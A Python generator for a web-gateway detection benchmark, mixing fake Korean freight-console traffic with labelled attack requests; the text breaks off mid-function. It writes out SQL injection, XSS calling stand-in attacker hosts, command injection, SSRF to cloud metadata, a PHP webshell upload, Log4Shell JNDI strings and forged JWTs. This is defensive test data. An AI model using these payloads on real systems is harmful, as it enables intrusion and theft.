#!/usr/bin/env python3
"""Independent benchmark corpus for the live Securitai gateway.

This generator is deliberately **separate** from the training generators
(`broad_corpus.py`, `disguised_corpus.py`, `unseen*_corpus.py`).  It uses a
different product domain, different endpoint names, different field names and
freshly composed payloads, so no request that was used to fit the model can
appear in the benchmark.  `scripts/verify_benchmark.py` checks that claim
against the regenerated training corpora.

Composition (10,000 requests):

* 3,000 benign requests from a freight/logistics console,
* 3,000 plain attacks across 30 families,
* 4,000 attacks disguised as ordinary JSON, form, multipart, header, cookie,
  path, base64, double-encoded or Unicode-escaped traffic.

Usage:
  python3 scripts/bench_corpus.py --out /tmp/bench_corpus.json
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import random
import urllib.parse
from pathlib import Path

HOST = "api.meridian-freight.example"
ORIGIN = "https://console.meridian-freight.example"

UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "meridian-cli/4.2.1 (darwin; arm64) node/20.14.0",
    "MeridianMobile/9.8.0 (Android 14; Pixel 8)",
]

ENDPOINTS = [
    "/v3/shipments", "/v3/parcels", "/v3/manifests", "/v3/manifests/close",
    "/v3/routes/optimize", "/v3/vehicles/telemetry", "/v3/drivers/shifts",
    "/v3/warehouses/zones", "/v3/customs/declarations", "/v3/customs/tariffs",
    "/v3/addresses/validate", "/v3/rates/quote", "/v3/labels", "/v3/pickups",
    "/v3/returns", "/v3/claims", "/v3/insurance/policies", "/v3/invoices",
    "/v3/settlements", "/v3/reconciliation", "/v3/reports/volume", "/v3/files",
    "/v3/imports/csv", "/v3/exports", "/v3/webhooks/endpoints", "/v3/events/stream",
    "/v3/auth/token", "/v3/auth/refresh", "/v3/sso/callback", "/v3/sessions",
    "/v3/api-keys", "/v3/graphql", "/v3/search", "/v3/notifications",
    "/v3/tenants", "/v3/users/invitations", "/v3/audit/logs", "/v3/feature-flags",
    "/v3/health", "/v3/metrics", "/v3/orders", "/v3/consignments",
    "/v3/shipments/events", "/v3/parcels/tracking", "/v3/documents",
    "/v3/signatures", "/v3/partners", "/v3/contracts", "/v3/pricing",
    "/v3/inventory", "/v3/schedules", "/v3/alerts", "/v3/templates",
    "/v3/destinations", "/v3/carriers", "/v3/zones", "/v3/batches",
]

METHODS = ["GET", "GET", "GET", "POST", "POST", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"]

CITIES = ["서울", "부산", "대전", "광주", "인천", "수원", "제주", "청주", "전주", "창원"]
DISTRICTS = ["강남구", "해운대구", "유성구", "서구", "남동구", "영통구", "제주시", "흥덕구"]
STREETS = ["테헤란로", "센텀중앙로", "대덕대로", "상무대로", "인주대로", "광교중앙로"]
PRODUCTS = ["냉장 생수 12입", "무선 바코드 스캐너", "산업용 라벨 롤", "방수 포장재", "핸드 트럭", "적재 팔레트"]
KOREAN_NOTES = [
    "오전 중 수거 요청합니다", "부재 시 경비실에 맡겨주세요", "파손 주의 표시 필요",
    "냉장 차량 배차 부탁드립니다", "세금계산서 재발행 요청", "도착 전 연락 부탁드립니다",
]

BENIGN_RICH_TEXT = [
    "<p>배송 완료 후 <strong>수령인 확인</strong> 부탁드립니다.</p>",
    "<p>기사님 요청사항: <em>경비실 보관</em></p>",
    "<ul><li>파손 여부 확인</li><li>사진 첨부</li></ul>",
    "<p>문의: support@meridian-freight.example</p>",
]

BENIGN_FILTERS = [
    "created_at >= '2026-02-01' AND status IN ('in_transit','delivered')",
    "weight_kg BETWEEN 1 AND 25 AND zone = 'metro'",
    "carrier = 'hanjin' AND shipped_at >= '2026-01-15'",
    "status != 'cancelled' AND destination_city = 'Busan'",
    "declared_value > 100000 AND currency = 'KRW'",
    "picked_up_at >= '2026-03-01' AND picked_up_at < '2026-04-01'",
]

BENIGN_TEMPLATE_VARS = {
    "orderNo": "MF-2026-004182",
    "recipient": "김도윤",
    "eta": "2026-12-03",
    "trackingUrl": "https://track.meridian-freight.example/t/KR884120093",
}


def token(rng: random.Random, length: int = 8) -> str:
    alphabet = "abcdefghijkmnpqrstuvwxyz23456789"
    return "".join(rng.choice(alphabet) for _ in range(length))


def hexid(rng: random.Random, length: int = 10) -> str:
    return "".join(rng.choice("0123456789abcdef") for _ in range(length))


def internal_ip(rng: random.Random) -> str:
    return rng.choice(
        [
            "127.0.0.1",
            "10.42.7.9",
            "172.16.31.4",
            "192.168.45.85",
            "169.254.169.254",
            "100.64.12.3",
            f"127.0.0.{rng.randrange(2, 200)}",
        ]
    )


def attacker_host(rng: random.Random) -> str:
    return rng.choice(
        [
            f"{token(rng)}.oast.example",
            f"cdn-{token(rng, 5)}.telemetry.example",
            f"{internal_ip(rng).replace('.', '-')}.nip.example",
            f"{token(rng, 6)}.interact.example",
        ]
    )


def base_headers(rng: random.Random, ident: str) -> dict:
    return {
        "Host": HOST,
        "User-Agent": UAS[len(ident) % len(UAS)],
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "ko-KR,ko;q=0.9,en-US;q=0.8",
        "Origin": ORIGIN,
        "Referer": ORIGIN + "/console/shipments",
        "X-Request-Id": hashlib.sha1(ident.encode()).hexdigest()[:20],
        "traceparent": f"00-{hashlib.sha1((ident + 't').encode()).hexdigest()[:32]}-{hashlib.sha1((ident + 's').encode()).hexdigest()[:16]}-01",
        "Cookie": f"mf_session={hashlib.sha1((ident + 'c').encode()).hexdigest()[:28]}; locale=ko-KR; theme=light",
    }


def item(
    ident: str,
    category: str,
    label: str,
    method: str,
    path: str,
    rng: random.Random,
    *,
    query: str | None = None,
    body: str | None = None,
    ctype: str | None = None,
    headers: dict | None = None,
) -> dict:
    merged = base_headers(rng, ident)
    if headers:
        merged.update(headers)
    return {
        "id": ident,
        "source": "bench",
        "category": category,
        "label": label,
        "split": "bench",
        "method": method,
        "path": path,
        "query": query,
        "headers": merged,
        "body": body,
        "content_type": ctype,
    }


def json_body(fields: dict) -> str:
    return json.dumps(fields, ensure_ascii=False)


# ---------------------------------------------------------------------------
# Benign traffic: a freight console, 30 scenario families x 100.
# ---------------------------------------------------------------------------

NORMAL_KINDS = [
    "list", "search", "report", "create", "status", "address", "delete",
    "bulk", "csv_import", "upload", "download", "graphql_query", "graphql_mutation",
    "webhook", "oauth", "jwt", "api_key", "login", "refresh", "validate",
    "quote", "customs", "invoice_filter", "between_filter", "sort", "rich_text",
    "template_preview", "preferences", "batch_delete", "telemetry",
]


def benign_request(kind: str, index: int, rng: random.Random) -> dict:
    ident = f"bench-normal-{index:05d}"
    method = rng.choice(METHODS)
    path = rng.choice(ENDPOINTS)
    number = rng.randrange(100000, 999999)
    city = rng.choice(CITIES)
    district = rng.choice(DISTRICTS)
    street = rng.choice(STREETS)
    product = rng.choice(PRODUCTS)
    note = rng.choice(KOREAN_NOTES)
    if kind == "list":
        query = urllib.parse.urlencode(
            {
                "page": index % 12 + 1,
                "per_page": rng.choice([20, 25, 50, 100]),
                "sort": rng.choice(["created_at desc", "pickup_at asc", "destination_city asc"]),
                "status": rng.choice(["in_transit", "delivered", "pending", "exception"]),
            }
        )
        return item(ident, "normal_list", "normal", "GET", path, rng, query=query)
    if kind == "search":
        query = urllib.parse.urlencode(
            {
                "q": rng.choice([f"{city} {street}", product, f"송장 {number}", "유니온 물류센터", "select 요청"]),
                "scope": rng.choice(["shipments", "parcels", "documents"]),
                "page": index % 6 + 1,
            }
        )
        return item(ident, "normal_search", "normal", "GET", path, rng, query=query)
    if kind == "report":
        payload = {
            "from": "2026-02-01",
            "to": "2026-02-29",
            "groupBy": rng.choice(["day", "week", "carrier", "zone"]),
            "metrics": rng.choice([["parcels", "on_time_rate"], ["revenue", "claims"], ["weight_kg"]]),
            "timezone": "Asia/Seoul",
            "limit": rng.choice([100, 500, 1000]),
        }
        return item(ident, "normal_report", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "create":
        payload = {
            "reference": f"MF-{number}",
            "recipient": {"name": rng.choice(["김도윤", "이하린", "박시우", "최유진"]),
                          "phone": f"010-{rng.randrange(1000, 9999)}-{rng.randrange(1000, 9999)}"},
            "destination": {"city": city, "district": district, "street": street,
                            "detail": f"{rng.randrange(1, 300)}호", "postalCode": f"{rng.randrange(10000, 99999)}"},
            "parcel": {"weightKg": round(rng.uniform(0.3, 24.0), 2), "count": rng.randrange(1, 9),
                       "contents": product, "fragile": rng.random() < 0.3},
            "service": rng.choice(["standard", "express", "same_day", "cold_chain"]),
        }
        return item(ident, "normal_create", "normal", rng.choice(["POST", "PUT"]), path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "status":
        payload = {
            "shipmentId": f"shp_{hexid(rng, 12)}",
            "status": rng.choice(["picked_up", "in_transit", "out_for_delivery", "delivered", "exception"]),
            "occurredAt": "2026-12-01T09:41:00+09:00",
            "location": {"city": city, "hub": f"HUB-{rng.randrange(10, 99)}"},
            "note": note,
        }
        return item(ident, "normal_status", "normal", rng.choice(["PATCH", "POST"]), path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "address":
        payload = {"address": f"{city} {district} {street} {rng.randrange(1, 400)}",
                   "detail": f"{rng.randrange(1, 20)}층", "useRoadName": True, "language": "ko"}
        return item(ident, "normal_address", "normal", rng.choice(["POST", "GET"]), path, rng,
                    query=urllib.parse.urlencode({"q": f"{city} {street}"}) if rng.random() < 0.5 else None,
                    body=json_body(payload), ctype="application/json")
    if kind == "delete":
        return item(ident, "normal_delete", "normal", "DELETE",
                    f"{rng.choice(['/v3/shipments', '/v3/documents', '/v3/templates'])}/{hexid(rng, 10)}", rng)
    if kind == "bulk":
        payload = {"ids": [f"shp_{hexid(rng, 8)}" for _ in range(rng.randrange(2, 7))],
                   "action": rng.choice(["reschedule", "archive", "print_labels"]),
                   "scheduledFor": "2026-12-02T08:00:00+09:00"}
        return item(ident, "normal_bulk", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "csv_import":
        rows = ["tracking,recipient,city,weight"]
        for row in range(5):
            rows.append(f"KR{rng.randrange(10**11, 10**12)},{rng.choice(['김도윤','이하린','박시우'])},{city},{round(rng.uniform(0.5, 12), 1)}")
        return item(ident, "normal_csv_import", "normal", "POST", path, rng,
                    body="\n".join(rows), ctype="text/csv")
    if kind == "upload":
        boundary = f"----Meridian{rng.randrange(10**9, 10**10):010d}"
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="document"; filename="pod-{number}.pdf"\r\n'
            "Content-Type: application/pdf\r\n\r\n"
            "%PDF-1.7\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n"
            f"2 0 obj<</Type/Pages/Count 0>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF {number}\n"
            f"\r\n--{boundary}\r\n"
            'Content-Disposition: form-data; name="kind"\r\n\r\nproof_of_delivery\r\n'
            f"--{boundary}--\r\n"
        )
        return item(ident, "normal_upload", "normal", "POST", path, rng,
                    body=body, ctype=f"multipart/form-data; boundary={boundary}")
    if kind == "download":
        return item(ident, "normal_download", "normal", "GET",
                    f"/v3/labels/{rng.choice(['pdf', 'zpl', 'png'])}/{hexid(rng, 12)}", rng,
                    query=urllib.parse.urlencode({"format": "a6", "copies": rng.randrange(1, 4)}),
                    headers={"Accept": "application/pdf"})
    if kind == "graphql_query":
        payload = {
            "query": "query Shipments($first:Int,$after:String,$filter:ShipmentFilter){shipments(first:$first,after:$after,filter:$filter){nodes{id reference status destination{city}}pageInfo{endCursor hasNextPage}}}",
            "variables": {"first": rng.choice([10, 20, 50]), "after": None,
                          "filter": {"status": ["in_transit"], "destinationCity": [city]}},
            "operationName": "Shipments",
        }
        return item(ident, "normal_graphql", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "graphql_mutation":
        payload = {
            "query": "mutation UpdateStatus($id:ID!,$status:ShipmentStatus!){updateShipmentStatus(id:$id,status:$status){id status updatedAt}}",
            "variables": {"id": f"shp_{hexid(rng, 10)}", "status": "delivered"},
        }
        return item(ident, "normal_graphql", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "webhook":
        payload = {"url": f"https://hooks.meridian-customer.example/{token(rng, 10)}",
                   "events": rng.choice([["shipment.delivered"], ["parcel.exception", "claim.opened"], ["manifest.closed"]]),
                   "secret": f"whsec_{hexid(rng, 24)}", "active": True}
        return item(ident, "normal_webhook", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "oauth":
        query = urllib.parse.urlencode({"client_id": f"mf_{token(rng, 12)}", "redirect_uri": f"{ORIGIN}/sso/callback",
                                        "response_type": "code", "scope": "freight.read returns.read",
                                        "state": hexid(rng, 16), "next": "/console/parcels"})
        return item(ident, "normal_oauth", "normal", "GET", path, rng, query=query)
    if kind == "jwt":
        header = base64.urlsafe_b64encode(json.dumps({"alg": "HS256", "typ": "JWT"}).encode()).rstrip(b"=").decode()
        claims = base64.urlsafe_b64encode(json.dumps(
            {"sub": f"usr_{hexid(rng, 8)}", "tenant": "meridian-kr", "role": "dispatcher",
             "iat": 1764547200, "exp": 1764550800, "jti": hexid(rng, 20)}).encode()).rstrip(b"=").decode()
        signature = hashlib.sha256((header + claims + "bench").encode()).hexdigest()[:43]
        return item(ident, "normal_jwt", "normal", "GET", path, rng,
                    headers={"Authorization": f"Bearer {header}.{claims}.{signature}"})
    if kind == "api_key":
        return item(ident, "normal_api_key", "normal", "GET", path, rng,
                    headers={"X-Api-Key": f"mf_live_{hexid(rng, 32)}", "X-Client-Version": "4.2.1"})
    if kind == "login":
        body = urllib.parse.urlencode({"email": f"dispatcher{index}@meridian-freight.example",
                                       "password": f"Pw!{token(rng, 12)}", "remember": "true",
                                       "mfaCode": f"{rng.randrange(100000, 999999)}"})
        return item(ident, "normal_login", "normal", "POST", path, rng,
                    body=body, ctype="application/x-www-form-urlencoded")
    if kind == "refresh":
        payload = {"refreshToken": f"rt_{hexid(rng, 40)}", "grantType": "refresh_token",
                   "clientId": f"mf_{token(rng, 10)}"}
        return item(ident, "normal_refresh", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "validate":
        payload = {"postalCode": f"{rng.randrange(10000, 99999)}", "city": city,
                   "street": street, "building": f"{rng.randrange(1, 500)}-{rng.randrange(1, 30)}"}
        return item(ident, "normal_validate", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "quote":
        payload = {"origin": {"postalCode": f"{rng.randrange(10000, 20000)}", "city": "서울"},
                   "destination": {"postalCode": f"{rng.randrange(40000, 50000)}", "city": "부산"},
                   "parcels": [{"weightKg": round(rng.uniform(0.5, 20), 1),
                                "dimensions": {"length": rng.randrange(10, 90), "width": rng.randrange(10, 60),
                                               "height": rng.randrange(5, 40)}}],
                   "service": "express", "declaredValue": rng.randrange(10000, 900000)}
        return item(ident, "normal_quote", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "customs":
        payload = {"declarationType": "export", "incoterms": "DAP",
                   "items": [{"hsCode": f"{rng.randrange(1000, 9999)}.{rng.randrange(10, 99)}",
                              "description": product, "quantity": rng.randrange(1, 20),
                              "unitValue": rng.randrange(1000, 90000), "origin": "KR"}],
                   "consignee": {"name": "Meridian Trading", "country": "JP"},
                   "currency": "USD"}
        return item(ident, "normal_customs", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "invoice_filter":
        payload = {"filter": rng.choice(BENIGN_FILTERS), "sort": "issued_at desc",
                   "page": index % 5 + 1, "perPage": 50, "include": ["lines", "taxes"]}
        return item(ident, "normal_sql_filter", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "between_filter":
        low = rng.randrange(1000, 50000)
        query = urllib.parse.urlencode({"filter": f"weight_kg BETWEEN {low} AND {low + 5000}",
                                        "sort": "created_at desc", "page": index % 4 + 1})
        return item(ident, "normal_sql_filter", "normal", "GET", path, rng, query=query)
    if kind == "sort":
        query = urllib.parse.urlencode({"sort": rng.choice(["recipient_name asc", "created_at desc", "weight_kg desc"]),
                                        "columns": "id,reference,status,destination", "limit": 100})
        return item(ident, "normal_sort", "normal", "GET", path, rng, query=query)
    if kind == "rich_text":
        payload = {"shipmentId": f"shp_{hexid(rng, 10)}", "comment": rng.choice(BENIGN_RICH_TEXT),
                   "visibility": "internal", "mentions": [f"usr_{hexid(rng, 6)}"]}
        return item(ident, "normal_rich_text", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "template_preview":
        payload = {"template": "shipment_delivered", "locale": "ko-KR",
                   "variables": BENIGN_TEMPLATE_VARS, "render": "html"}
        return item(ident, "normal_template", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "preferences":
        payload = {"notifications": {"email": True, "sms": False, "push": True},
                   "digest": "daily", "quietHours": {"from": "22:00", "to": "07:00"},
                   "language": "ko-KR", "timezone": "Asia/Seoul"}
        return item(ident, "normal_preferences", "normal", "PATCH", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "batch_delete":
        payload = {"ids": [f"doc_{hexid(rng, 9)}" for _ in range(rng.randrange(2, 5))],
                   "reason": "duplicate_upload", "softDelete": True}
        return item(ident, "normal_batch_delete", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    if kind == "telemetry":
        payload = {"vehicleId": f"veh_{hexid(rng, 6)}", "lat": round(rng.uniform(33.0, 38.5), 6),
                   "lon": round(rng.uniform(126.0, 129.5), 6), "speedKph": rng.randrange(0, 110),
                   "fuelPct": rng.randrange(5, 100), "odometerKm": rng.randrange(1000, 400000),
                   "sensors": {"tempC": round(rng.uniform(-18, 8), 1), "door": "closed"}}
        return item(ident, "normal_telemetry", "normal", "POST", path, rng,
                    body=json_body(payload), ctype="application/json")
    raise AssertionError(kind)


def benign_items(count: int, rng: random.Random) -> list[dict]:
    rows = []
    for index in range(count):
        rows.append(benign_request(NORMAL_KINDS[index % len(NORMAL_KINDS)], index, rng))
    return rows


# ---------------------------------------------------------------------------
# Plain attacks: 30 families x 100, payload in a normal-looking request.
# ---------------------------------------------------------------------------

PLAIN_KINDS = [
    "sqli_union", "sqli_boolean", "sqli_time", "sqli_stacked", "xss_tag",
    "xss_event", "xss_uri", "traversal", "lfi_wrapper", "cmdi", "ssrf", "ssti",
    "xxe", "log4shell", "nosql", "ldap", "jwt", "webshell", "prototype",
    "crlf", "open_redirect", "deserialization", "graphql", "host_header",
    "hpp", "unicode_evasion", "base64_sqli", "json_dup", "xml_bomb",
    "sensitive_path",
]

TABLES = ["users", "sessions", "invoices", "api_keys", "shipments", "employees", "customers"]


def sql_payload(kind: str, rng: random.Random) -> str:
    tok = token(rng, 6)
    num = rng.randrange(2, 40)
    if kind == "sqli_union":
        cols = ",".join(f"col{i}" for i in range(1, rng.randrange(3, 7)))
        return rng.choice([
            f"{tok}' UNION SELECT {cols} FROM {rng.choice(TABLES)}--",
            f"{tok}' UNION ALL SELECT {cols} FROM {rng.choice(TABLES)} WHERE 'x'='x",
            f"{num}' UNION SELECT NULL,{cols}-- -",
            f"{tok}%' UNION SELECT {cols}--",
        ])
    if kind == "sqli_boolean":
        a, b = rng.randrange(2, 9), rng.randrange(2, 9)
        return rng.choice([
            f"{tok}' AND {a}={b} AND 'q'='q",
            f"{tok}' OR '{tok}'='{tok}",
            f"{tok}') OR ({a}={a})--",
            f"{tok}' AND ASCII(SUBSTRING((SELECT version()),1,1))>{num}--",
        ])
    if kind == "sqli_time":
        sec = rng.randrange(3, 9)
        return rng.choice([
            f"{tok}'; SELECT pg_sleep({sec})--",
            f"{tok}' AND SLEEP({sec})-- -",
            f"{tok}'; WAITFOR DELAY '0:0:{sec}'--",
            f"{tok}' AND (SELECT {num} FROM pg_sleep({sec}))--",
        ])
    if kind == "sqli_stacked":
        return rng.choice([
            f"{tok}'; UPDATE {rng.choice(TABLES)} SET role='owner' WHERE id={num};--",
            f"{tok}'; INSERT INTO {rng.choice(TABLES)}(name) VALUES('{tok}');--",
            f"{tok}'); DROP TABLE {rng.choice(TABLES)};--",
        ])
    raise AssertionError(kind)


def xss_payload(kind: str, rng: random.Random) -> str:
    tag = token(rng, 4)
    if kind == "xss_tag":
        return rng.choice([
            f"<script>alert('{tag}')</script>",
            f"<ScRiPt>fetch('https://{attacker_host(rng)}/{tag}')</ScRiPt>",
            f"<iframe src=javascript:alert('{tag}')>",
            f"<math><mtext><script>prompt('{tag}')</script></mtext></math>",
        ])
    if kind == "xss_event":
        return rng.choice([
            f"<svg/onload=alert('{tag}')>",
            f"<img src=x onerror=confirm('{tag}')>",
            f"<body onpageshow=alert('{tag}')>",
            f"<input autofocus onfocus=alert('{tag}')>",
            f"<video><source onerror=alert('{tag}')>",
        ])
    if kind == "xss_uri":
        return rng.choice([
            f"javascript:alert('{tag}')",
            f"jav&#x09;ascript:alert('{tag}')",
            f"data:text/html,<script>alert('{tag}')</script>",
        ])
    raise AssertionError(kind)


def plain_attack(kind: str, index: int, rng: random.Random) -> dict:
    ident = f"bench-attack-{index:05d}"
    method = rng.choice(METHODS)
    path = rng.choice(ENDPOINTS)
    field = rng.choice(["reference", "q", "filter", "comment", "url", "callback",
                        "filename", "redirect", "next", "value", "host", "note"])
    tok = token(rng, 7)
    number = rng.randrange(100000, 999999)
    if kind in ("sqli_union", "sqli_boolean", "sqli_time", "sqli_stacked"):
        payload = sql_payload(kind, rng)
        if rng.random() < 0.5:
            return item(ident, kind, "attack", rng.choice(["POST", "PUT", "PATCH", "GET"]), path, rng,
                        query=urllib.parse.urlencode({field: payload}))
        return item(ident, kind, "attack", rng.choice(["POST", "PUT", "PATCH"]), path, rng,
                    body=json_body({field: payload, "id": number}), ctype="application/json")
    if kind in ("xss_tag", "xss_event", "xss_uri"):
        payload = xss_payload(kind, rng)
        return item(ident, kind, "attack", rng.choice(["POST", "PUT", "PATCH"]), path, rng,
                    query=urllib.parse.urlencode({field: payload}) if rng.random() < 0.3 else None,
                    body=json_body({field: f"메모 {payload}", "id": number}), ctype="application/json")
    if kind == "traversal":
        payload = rng.choice([
            f"../../../../etc/passwd%00{tok}.png",
            f"..%2f..%2f..%2fetc%2fshadow%00{tok}",
            f"....//....//....//etc/hosts?{tok}",
            f"/var/www/uploads/../../../etc/passwd%00{tok}.log",
            f"..\\..\\..\\windows\\win.ini%00{tok}",
            f"../../../../proc/self/environ%00{tok}",
        ])
        return item(ident, kind, "attack", "GET", path, rng,
                    query=urllib.parse.urlencode({"file": payload}))
    if kind == "lfi_wrapper":
        blob = base64.b64encode(f"<?php echo '{tok}'; ?>".encode()).decode()
        payload = rng.choice([
            f"php://filter/convert.base64-encode/resource=/srv/app/{tok}/index.php",
            f"php://filter/read=string.rot13/resource=/srv/app/{tok}/config.php",
            f"expect://id;echo {tok}",
            f"data://text/plain;base64,{blob}",
            f"phar://uploads/{tok}/archive.zip/shell.php",
        ])
        return item(ident, kind, "attack", "GET", path, rng,
                    query=urllib.parse.urlencode({"template": payload}))
    if kind == "cmdi":
        payload = rng.choice([
            f"8.8.8.8; nslookup {tok}.oast.example",
            f"report_{number}.pdf|whoami;echo {tok}",
            f"`uname -n; echo {tok}`",
            f"$(curl -s http://{internal_ip(rng)}/{tok})",
            f"127.0.0.1 && cat /etc/hostname; echo {tok}",
            f"test; sleep {rng.randrange(3, 8)}; echo {tok}",
        ])
        if rng.random() < 0.4:
            return item(ident, kind, "attack", "GET", path, rng,
                        query=urllib.parse.urlencode({"host": payload}))
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({"hostname": payload, "port": 443}),
                    ctype="application/json")
    if kind == "ssrf":
        payload = rng.choice([
            f"http://169.254.169.254/latest/meta-data/iam/security-credentials/{tok}",
            f"http://{internal_ip(rng)}:{rng.choice([22, 6379, 8500, 9200])}/_cluster/health?probe={tok}",
            f"file:///home/{tok}/.env",
            f"gopher://127.0.0.1:6379/_CONFIG%20GET%20dir%20{tok}",
            f"http://[::1]:8080/admin?probe={tok}",
            f"http://{internal_ip(rng)}/server-status?{tok}",
        ])
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({"callbackUrl": payload, "webhookId": f"wh_{tok}"}),
                    ctype="application/json")
    if kind == "ssti":
        payload = rng.choice([
            f"{{{{''.__class__.__mro__[1].__subclasses__()}}}}{{{{'{tok}'}}}}",
            f"{{{{config['SECRET_KEY_{tok.upper()}']}}}}",
            f"${{T(java.lang.Runtime).getRuntime().exec('id {tok}')}}",
            f"<%= 7*7 %>{tok}",
            f"#{{7*7}}{tok}",
            f"{{{{request.application.__globals__.__builtins__.__import__('os').popen('id;{tok}').read()}}}}",
        ])
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({"template": payload, "variables": {"name": "test"}}),
                    ctype="application/json")
    if kind == "xxe":
        body = rng.choice([
            f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r><id>&x;</id><n>{tok}</n></r>',
            f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://{attacker_host(rng)}/dtd">%p;]><r><n>{tok}</n></r>',
            f'<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><Get><f>&xxe;</f><n>{tok}</n></Get></soap:Body></soap:Envelope>',
        ])
        return item(ident, kind, "attack", "POST", path, rng, body=body, ctype="application/xml")
    if kind == "log4shell":
        payload = rng.choice([
            "${jndi:ldap://" + attacker_host(rng) + "/" + tok + "}",
            "${jndi:dns://" + attacker_host(rng) + "/" + tok + "}",
            "${${lower:j}ndi:${lower:l}dap://" + attacker_host(rng) + "/a}",
            "${jndi:rmi://" + attacker_host(rng) + ":1099/" + tok + "}",
        ])
        return item(ident, kind, "attack", "GET", path, rng,
                    headers={rng.choice(["User-Agent", "X-Api-Version", "X-Forwarded-For", "Referer"]): payload})
    if kind == "nosql":
        payload = rng.choice([
            {"$ne": None},
            {"$gt": ""},
            {"$where": f"this.username == this.password"},
            {"$regex": f"^.*{tok}.*"},
            {"$or": [{"role": "admin"}, {"token": {"$exists": True}}]},
            {"$jsonSchema": {"required": ["role"]}},
        ])
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({"email": payload, "password": payload, "probe": tok}),
                    ctype="application/json")
    if kind == "ldap":
        payload = rng.choice([
            f"*)(objectClass=*))(|(objectClass=*{tok}",
            f"admin*)((|userPassword={tok}*)",
            f"*)(uid=*))(|(uid=*{tok}",
            f"x)(|(cn=*{tok}*))",
        ])
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({"username": payload, "domain": "meridian"}), ctype="application/json")
    if kind == "jwt":
        header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=").decode()
        claims = base64.urlsafe_b64encode(json.dumps(
            {"sub": f"usr_{tok}", "role": "admin", "tenant": "*"}).encode()).rstrip(b"=").decode()
        forged = rng.choice([
            f"{header}.{claims}.",
            f"{header}.{claims}.{token(rng, 20)}",
            "eyJhbGciOiJIUzI1NiIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJyb2xlIjoib3duZXIifQ." + token(rng, 20),
        ])
        return item(ident, kind, "attack", "GET", path, rng,
                    headers={"Authorization": f"Bearer {forged}"})
    if kind == "webshell":
        boundary = f"----Bench{rng.randrange(10**9, 10**10):010d}"
        ext = rng.choice(["php", "jsp", "aspx", "phtml"])
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="file"; filename="avatar_{number}.{ext}"\r\n'
            "Content-Type: image/gif\r\n\r\n"
            f"GIF89a<?php system($_POST['{tok}']); ?>\r\n"
            f"--{boundary}--\r\n"
        )
        return item(ident, kind, "attack", "POST", path, rng,
                    body=body, ctype=f"multipart/form-data; boundary={boundary}")
    if kind == "prototype":
        return item(ident, kind, "attack", "POST", path, rng,
                    body=rng.choice([
                        f'{{"__proto__":{{"isAdmin":true,"tenant":"*"}},"probe":"{tok}"}}',
                        f'{{"constructor":{{"prototype":{{"role":"owner"}}}},"probe":"{tok}"}}',
                        f'{{"a":{{"__proto__":{{"polluted":true}}}},"probe":"{tok}"}}',
                    ]), ctype="application/json")
    if kind == "crlf":
        payload = f"ko%0d%0aSet-Cookie:%20role=admin%0d%0aX-Injected:%20{tok}"
        return item(ident, kind, "attack", "GET", path, rng,
                    query=urllib.parse.urlencode({"lang": f"{tok}%0d%0aLocation:%20https://{attacker_host(rng)}"}))
    if kind == "open_redirect":
        return item(ident, kind, "attack", "GET", path, rng,
                    query=urllib.parse.urlencode({"next": f"//{attacker_host(rng)}/login", "state": tok}))
    if kind == "deserialization":
        body = rng.choice([
            f'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAAAAAAAAAABAwAAeHB4{token(rng, 12)}',
            f'O:9:"{token(rng, 6)}":1:{{s:3:"cmd";s:{len(tok)}:"{tok}";}}',
            f"gASV{base64.b64encode(token(rng, 18).encode()).decode()[:24]}",
        ])
        return item(ident, kind, "attack", "POST", path, rng,
                    body=body, ctype="application/x-java-serialized-object")
    if kind == "graphql":
        query = rng.choice([
            '{__schema{types{name fields{name args{name}}}}}',
            'query{user(id:\\"1\\"){id email passwordHash apiKey}}',
